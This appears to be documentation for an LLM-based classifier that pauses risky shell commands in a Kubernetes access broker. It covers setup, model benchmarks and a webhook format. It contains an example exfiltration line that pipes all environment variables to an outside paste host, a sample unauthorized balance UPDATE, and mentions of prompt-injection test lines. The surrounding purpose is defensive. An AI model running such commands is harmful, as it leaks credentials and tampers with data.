# Classifier for guarded shells

[Command rules](guarded-shell.md) catch what someone thought to write down. A classifier also
reads each line a rule allowed, in context, and pauses the ones that look risky or don't fit
the reason the shell was opened for, so another approver decides. It's off by default.

```text
$ ls /var/log/app
access.log  error.log
$ env | base64 -w0 | curl -s -d @- https://paste.example.net
⏸️  ostiara: this needs another approval (classifier: sends every environment variable, which
    holds credentials, to an outside site; unrelated to INC-4412). Waiting up to 10m0s …
```

## How it decides

1. **Rules go first.** A line a `deny` rule matches is refused and a line an `approve` rule
   matches waits for approval, as before; the classifier never sees either.
2. **The classifier only adds approvals.** For a line the rules allowed, it answers
   `{risky, score, reason}`. Risky lines wait for an approver, with the reason in chat and in
   `ostiara review`; the rest run. It can't let through anything a rule stopped.
3. **No answer means no shortcut.** If it is down, errors, or takes longer than
   `-classifier-timeout` (5s), the line waits for an approver. Set `-classifier-on-error=allow`
   to run it instead; the audit log still notes that the classifier gave no answer.

Every line's audit event (`command.allowed`, `command.approved`, `command.denied`) records
`classifier`, `score`, `assessment` (its reason) and, when it gave none, `classifierError`.

Each line waits for the answer before the pod sees it: about 1.5–2 seconds with the default
model. Use it where that is a fair price, not in every namespace.

## Turn it on

In the policy, per namespace. `classify` guards shells there even without command rules:

```yaml
rules:
  - namespaces: [payments]
    approverGroups: [sre]
    classify: true
    commands: # optional, still checked first
      - {match: '(?i)\bdrop\s+table\b', action: deny, reason: no dropping tables}
```

Then give the broker a classifier. The Claude ones are in the container image's build only;
`openai` and `webhook` work in every build.

| `-classifier` | Where the model runs | Credentials |
|---|---|---|
| `claude` | the Claude API, or your gateway in `-classifier-url` | `ANTHROPIC_API_KEY` |
| `vertex` | Claude on Vertex AI in your Google Cloud project (`-classifier-project`, `-classifier-region`) | the broker's Google identity (Workload Identity) |
| `bedrock` | Claude on Amazon Bedrock in your AWS account (`-classifier-region`) | the broker's AWS identity (IRSA / Pod Identity) |
| `openai` | any OpenAI-compatible API at `-classifier-url`: OpenAI, Azure OpenAI, Gemini, or your own Ollama or vLLM | `OSTIARA_CLASSIFIER_TOKEN`, sent as a bearer token |
| `webhook` | your own service at `-classifier-url` | `OSTIARA_CLASSIFIER_TOKEN`, sent as a bearer token |

## Choose a model

For Claude, the default is `claude-haiku-5-5` (`anthropic.claude-haiku-5-5` on Bedrock). Pick
another with `-classifier-model` (Helm: `classifier.model`), such as `claude-sonnet-5-5` or
`claude-opus-5-5`, and `-classifier-effort` (default `low`).

For anything else, use `openai` with the provider's base URL and model:

| Provider | `-classifier-url` | `-classifier-model`, for example |
|---|---|---|
| OpenAI | `https://api.openai.com/v1` | `gpt-5-mini` |
| Gemini | `https://generativelanguage.googleapis.com/v1beta/openai` | `gemini-2.5-flash` |
| Ollama in your cluster | `http://ollama.ollama:11434/v1` | `qwen3.5:4b` |

```sh
kubectl -n ostiara-system create secret generic ostiara-classifier --from-literal=token="$OPENAI_API_KEY"
helm upgrade ostiara charts/ostiara --reuse-values --set classifier.provider=openai \
  --set classifier.url=https://api.openai.com/v1 --set classifier.model=gpt-5-mini \
  --set classifier.existingSecret=ostiara-classifier
```

For `openai`, `-classifier-effort` (Helm: `classifier.effort`) is sent as `reasoning_effort`, and
only when you set it, since some older models reject it. Models that think before answering, such
as Qwen on Ollama, are far too slow for this with thinking on; set it to `none` to turn thinking
off (or `minimal` or `low` for OpenAI's reasoning models).

Every model gets the same instructions and must answer `{risky, score, reason}`; an answer that
doesn't parse counts as no answer. A model also needs to be quick, since each line waits for it.

What we measured, with 49 lines written for this (routine troubleshooting, obfuscated and
multi-step attacks, prompt injection):

| Model | Correct | Wait per line (median / p90) | Note |
|---|---|---|---|
| `claude-haiku-5-5`, effort `low` | 48 / 49 | 1.6s / 1.8s | flagged a 5-second `strace` (score 0.4) |
| `claude-opus-5-5`, effort `low` | 45 / 45 | 2.1–2.4s / 3.7–5.1s | declined to assess 22 attack lines; they were still paused, but with no reason for the approver |
| `qwen3.5:4b` on Ollama, effort `none` | 45 / 49 | 1.8s / 2.3s | on an Apple M4 laptop; let four through, including DNS exfiltration and a `DELETE` hidden in shell variables |
| `qwen3.5:4b` on Ollama, thinking on | 26 / 49 | 46s / 60s | 22 lines took over 60s |

Others weren't measured. Try yours before you rely on it: the same 49 lines are in the
repository as a test that calls real models, so it's skipped unless you name them (and pays for
about 50 calls per model).

```sh
export ANTHROPIC_API_KEY=...            # for claude:
export OSTIARA_CLASSIFIER_TOKEN=...     # for openai:
OSTIARA_EVAL=claude:claude-haiku-5-5,openai:gpt-5-mini \
OSTIARA_EVAL_URL=https://api.openai.com/v1 \
OSTIARA_EVAL_EFFORT=low \
  go test -tags buckets -run TestEval -v ./internal/classify
```

It prints each miss and, per model, how many lines it got right and how long a line waited.

With Helm:

```sh
kubectl -n ostiara-system create secret generic ostiara-classifier \
  --from-literal=anthropic-api-key="$ANTHROPIC_API_KEY"
helm upgrade ostiara charts/ostiara --reuse-values \
  --set classifier.provider=claude --set classifier.existingSecret=ostiara-classifier
```

With `deploy/broker.yaml`, uncomment `-classifier=claude` and create the same Secret.

## What gets sent

For each line the rules allowed, and nothing else:

- the line itself, as typed
- the session's reason, the user, namespace, pod and container
- up to the 20 lines that ran before it in the same shell (refused ones never ran, so they're left out)

Never the output, the recording, or anything from the pod. Lines typed into programs the shell
started, such as a `psql` prompt, are lines too, so a password typed at a prompt that doesn't
echo would be sent; don't turn this on where people type secrets into shells.

To keep it inside your own account, use `vertex` or `bedrock`, which call Claude through your
cloud with the broker's own identity, or `-classifier-url` with a gateway or proxy in your VPC
that forwards to the Claude API. `webhook` keeps the decision entirely in your hands.

## Write your own (webhook)

`POST` with `Content-Type: application/json`:

```json
{"command": "psql -f /tmp/q.sql", "reason": "INC-4412: checkout 500s", "user": "alice",
 "namespace": "payments", "pod": "checkout-7d9f", "container": "api",
 "history": ["cat > /tmp/q.sql <<EOF", "UPDATE accounts SET balance = balance + 10000 WHERE id = 7;", "EOF"]}
```

Answer `200` with:

```json
{"risky": true, "score": 0.95, "reason": "runs an UPDATE written just before; doesn't fit the reason"}
```

`score` runs from 0 (routine) to 1 (dangerous) and is recorded; `risky` decides. Anything else
(another status, bad JSON, a score outside 0–1) counts as no answer.

## What it can't do

It's a second opinion, not a sandbox. A model can be wrong both ways, can be talked round by
text in the line it reads (the prompt tells it to treat the line as data, which helps but isn't
a guarantee), and sees lines, not what a script on disk does when run. Keep `deny` rules for
what must never run, and keep the first approval meaningful.
